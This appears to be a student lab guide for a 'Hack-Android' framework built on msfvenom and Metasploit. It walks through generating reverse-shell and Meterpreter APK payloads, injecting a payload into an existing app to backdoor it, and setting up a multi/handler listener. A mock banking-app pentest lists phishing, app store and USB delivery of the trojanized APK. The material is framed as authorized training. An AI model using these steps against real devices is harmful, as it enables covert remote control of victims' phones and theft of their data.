# 🎓 Hack-Android Student Lab Guide

Complete laboratory exercises for learning Android security.

---

## 📚 Lab Overview

These labs teach practical Android penetration testing using the Hack-Android framework.

### Prerequisites
- Hack-Android installed and working
- Kali Linux or similar system
- Basic Linux command line knowledge
- Understanding of networking (IP, ports, protocols)

### Time Estimates
- Lab 1: 15 minutes
- Lab 2: 20 minutes
- Lab 3: 25 minutes
- Lab 4: 30 minutes
- **Total: ~90 minutes**

---

## 🔬 Lab 1: Payload Generation Basics

**Objective:** Generate your first Android payload

### Step 1: Start the framework
```bash
cd hack-android
sudo ./hack-android.sh
```

### Step 2: Select Option 1
```
[*] What would you like to do?
  1) Generate new APK payload
```

### Step 3: Enter configuration
```
Enter LHOST [192.168.1.100]: (press Enter to use your IP)
Enter LPORT [4444]: (press Enter to accept default)
Output filename [payload]: my_first_payload
```

### Step 4: Select payload type
```
[*] Choose payload:
  1) Reverse Shell (TCP)      ← Select this one
  2) Reverse Shell (HTTP)
  3) Meterpreter (TCP)
  4) Meterpreter (HTTP)
  5) Meterpreter (HTTPS)
```

### Step 5: Wait for generation

The framework will:
- Show progress messages
- Generate the APK using msfvenom
- Save it to `output/my_first_payload.apk`

### Step 6: Verify

```bash
# Check if file was created
ls -lh output/my_first_payload.apk

# Check file details
file output/my_first_payload.apk

# Check file hash
md5sum output/my_first_payload.apk
```

### Expected Output
```
-rw-r--r-- 1 root root 12.5M Apr 28 14:23 my_first_payload.apk
output/my_first_payload.apk: Zip archive data, at least v2.0 to extract
43f5c2a5a9d8e2f1b6c7a9d8e2f1b6c7  output/my_first_payload.apk
```

### Observations
- **Size:** ~12 MB for raw payload
- **Type:** It's a ZIP archive (APK = Android Package = ZIP)
- **Hash:** Unique identifier for the file

### Challenge
Create 3 different payloads with different options:
1. TCP reverse shell
2. HTTP meterpreter
3. HTTPS meterpreter

Compare their file sizes. Why are some larger?

---

## 🔬 Lab 2: APK Analysis

**Objective:** Analyze and understand APK structure

### Step 1: Extract an APK
```bash
# Create a working directory
mkdir -p labs/apk_analysis
cd labs/apk_analysis

# Copy a payload from previous lab
cp ../../output/my_first_payload.apk .

# View APK structure
unzip -l my_first_payload.apk | head -20
```

### Step 2: View APK manifest
```bash
# Extract manifest (requires aapt)
aapt dump badging my_first_payload.apk | head -20

# Or dump raw XML (requires apktool)
apktool d my_first_payload.apk
ls -la my_first_payload/
```

### Step 3: Analyze manifest
```bash
# View permissions requested
aapt dump badging my_first_payload.apk | grep permission

# Count files
unzip -l my_first_payload.apk | tail -1
```

### Step 4: Documentation

Create a report with:
- [ ] Total number of files
- [ ] APK package name
- [ ] Permissions requested
- [ ] Certificate information
- [ ] File size breakdown

### Questions to Answer
1. How many files are in a typical payload APK?
2. What permissions does it request?
3. Why does it request those permissions?
4. How is it different from a normal APK?

---

## 🔬 Lab 3: Payload Embedding

**Objective:** Backdoor an existing APK

### Step 1: Get a test APK

You'll need a small APK for this lab. Options:
- Create a dummy APK
- Use an existing app (with permission)
- Download a test APK

### Step 2: Start framework
```bash
sudo ./hack-android.sh
```

### Step 3: Select Option 2
```
2) Embed payload in existing APK
```

### Step 4: Enter paths and config
```
Original APK path: /path/to/app.apk
Enter LHOST: (your IP)
Enter LPORT: 4444
Select payload type: android/meterpreter/reverse_tcp
```

### Step 5: Wait for embedding

The tool will:
- Decompile the original APK
- Inject the payload
- Recompile the combined APK
- Save as `output/backdoored.apk`

### Step 6: Compare

```bash
# Compare sizes
ls -lh /path/to/app.apk output/backdoored.apk

# Compare structure
unzip -l /path/to/app.apk | tail -5
unzip -l output/backdoored.apk | tail -5
```

### Key Findings

- Original: ~5 MB
- Backdoored: ~17 MB (added payload + framework)
- Additional files added
- Manifest modified

### Lab Questions
1. What's the size increase?
2. What files were added?
3. What manifest changes were made?
4. Could antivirus detect this?

---

## 🔬 Lab 4: Complete Penetration Test Simulation

**Objective:** Simulate a complete pentest workflow

### Scenario
You're authorized to test a mobile app. Complete workflow:

### Step 1: Reconnaissance (simulate)
```bash
# Document target system
echo "Target: Mobile Banking App"
echo "Version: 2.0.1"
echo "Permissions: INTERNET, CONTACTS, CAMERA, SMS"
echo "Date: $(date)"
```

### Step 2: Exploitation (payload creation)
```
1. Run: sudo ./hack-android.sh
2. Option 1: Generate payload
3. Select: android/meterpreter/reverse_tcp
4. Set LHOST and LPORT
5. Name it: banking_app_exploit
```

### Step 3: Delivery (simulate)
```bash
# In real scenario, you'd:
# - Host it on a web server
# - Send via email
# - Distribute through app store
# - Physical USB delivery

# For this lab, just document:
echo "Delivery method: Email phishing"
echo "Target: test@company.com"
echo "Payload: banking_app_exploit.apk"
```

### Step 4: Post-Exploitation (simulate)
```bash
# Create listener script (would use Metasploit in real pentest)
mkdir -p labs/listener
cat > labs/listener/msf_handler.sh << 'EOF'
#!/bin/bash
# This would start Metasploit handler
# msfconsole -x "use exploit/multi/handler; set PAYLOAD android/meterpreter/reverse_tcp; set LHOST 192.168.1.100; set LPORT 4444; run"
echo "Listener would start here..."
EOF
```

### Step 5: Documentation
Create a penetration test report with:

```markdown
# Penetration Test Report

## Executive Summary
- Target tested
- Method used
- Results

## Methodology
1. Reconnaissance
   - App version: 2.0.1
   - Permissions: [list]

2. Exploitation
   - Payload type: meterpreter/reverse_tcp
   - Delivery: email

3. Post-exploitation
   - Shell obtained: Yes/No
   - Data accessed: [list]

## Findings
- Critical: [issues]
- High: [issues]
- Medium: [issues]

## Recommendations
1. Update to latest version
2. Implement code obfuscation
3. Add anti-tampering checks

## Conclusion
[Summary of test]
```

---

## 📋 Lab Checklist

### Lab 1 Completion
- [ ] Generated first payload
- [ ] Payload file created in output/
- [ ] Verified file with ls and md5sum
- [ ] Created 3 different payloads

### Lab 2 Completion
- [ ] Extracted APK using unzip
- [ ] Viewed APK manifest
- [ ] Analyzed permissions
- [ ] Created analysis report

### Lab 3 Completion
- [ ] Embedded payload in test APK
- [ ] Compared file sizes
- [ ] Analyzed added files
- [ ] Documented changes

### Lab 4 Completion
- [ ] Created mock pentest scenario
- [ ] Generated exploitation payload
- [ ] Documented methodology
- [ ] Created security report

---

## 🎯 Learning Outcomes

After completing all labs, you should understand:

### Technical Knowledge
✅ Android package structure
✅ APK format and composition
✅ Payload generation methods
✅ APK injection and modification
✅ Metasploit integration

### Practical Skills
✅ Using Hack-Android framework
✅ APK analysis tools
✅ File manipulation
✅ Log interpretation
✅ Report documentation

### Security Concepts
✅ Android vulnerabilities
✅ Penetration testing methodology
✅ Exploitation techniques
✅ Post-exploitation
✅ Defensive measures

### Professional Practices
✅ Authorized testing
✅ Documentation
✅ Reporting
✅ Ethical hacking
✅ Legal compliance

---

## 🔍 Troubleshooting Labs

### Lab 1 Issues

**Problem:** Payload generation fails
```bash
Solution:
1. Check internet connection: ping google.com
2. Verify msfvenom: which msfvenom
3. Check disk space: df -h
4. Review logs: cat .logs/hack-android.log
```

**Problem:** File not created
```bash
Solution:
1. Check output directory: ls -la output/
2. Check permissions: chmod 755 output/
3. Check disk space again
```

### Lab 2 Issues

**Problem:** aapt not found
```bash
Solution:
# Install aapt
sudo apt-get install android-framework-res aapt

# Or use aapt2
sudo apt-get install android-sdk-build-tools
```

**Problem:** unzip shows error
```bash
Solution:
# APK might be corrupted
# Regenerate from Lab 1
```

### Lab 3 Issues

**Problem:** Embedding fails
```bash
Solution:
1. Verify original APK is valid: unzip -t original.apk
2. Check apktool: which apktool
3. Review error in logs
4. Try a different APK
```

### Lab 4 Issues

**Problem:** Can't create simulation
```bash
Solution:
1. Create directories: mkdir -p labs/listener
2. Create scripts: cat > script.sh << 'EOF'
3. Document manually if needed
```

---

## 📚 Additional Resources

### Reading Materials
- Android Security Documentation: https://developer.android.com/training/articles/security-tips
- OWASP Mobile Top 10: https://owasp.org/www-project-mobile-top-10/
- Metasploit Framework Guide: https://docs.rapid7.com/metasploit/

### Tools Reference
- APKTool: https://ibotpeaches.github.io/Apktool/
- Metasploit: https://www.metasploit.com/
- Android Studio: https://developer.android.com/studio

---

## ✅ Lab Completion

After completing all 4 labs:

1. **Create final report:** `labs/REPORT.md`
   - Findings from each lab
   - Challenges encountered
   - Solutions implemented
   - Key learnings

2. **Submit checklist:** `labs/CHECKLIST.md`
   - Mark all completed items
   - Document issues and solutions
   - Note time spent

3. **Prepare for next:**
   - Advanced obfuscation
   - Custom payload development
   - Multi-stage exploitation
   - Android reversing

---

## 🎓 Instructor Notes

### Lab Setup (5 minutes per student)
1. Verify Hack-Android installed
2. Verify dependencies working
3. Create /tmp/workspace for students
4. Set up output directory

### Monitoring
- Watch logs during Labs 1 & 3
- Check output files after each lab
- Help with troubleshooting
- Take notes on common issues

### Grading Criteria
- [ ] All 4 labs attempted
- [ ] Output files created
- [ ] Reports completed
- [ ] Understanding demonstrated
- [ ] Professional documentation

---

**Good luck with your labs! 🎓**

For questions or issues, check README.md or INSTALL.md

---

**Lab Version:** 1.0
**Last Updated:** 2024-04-28
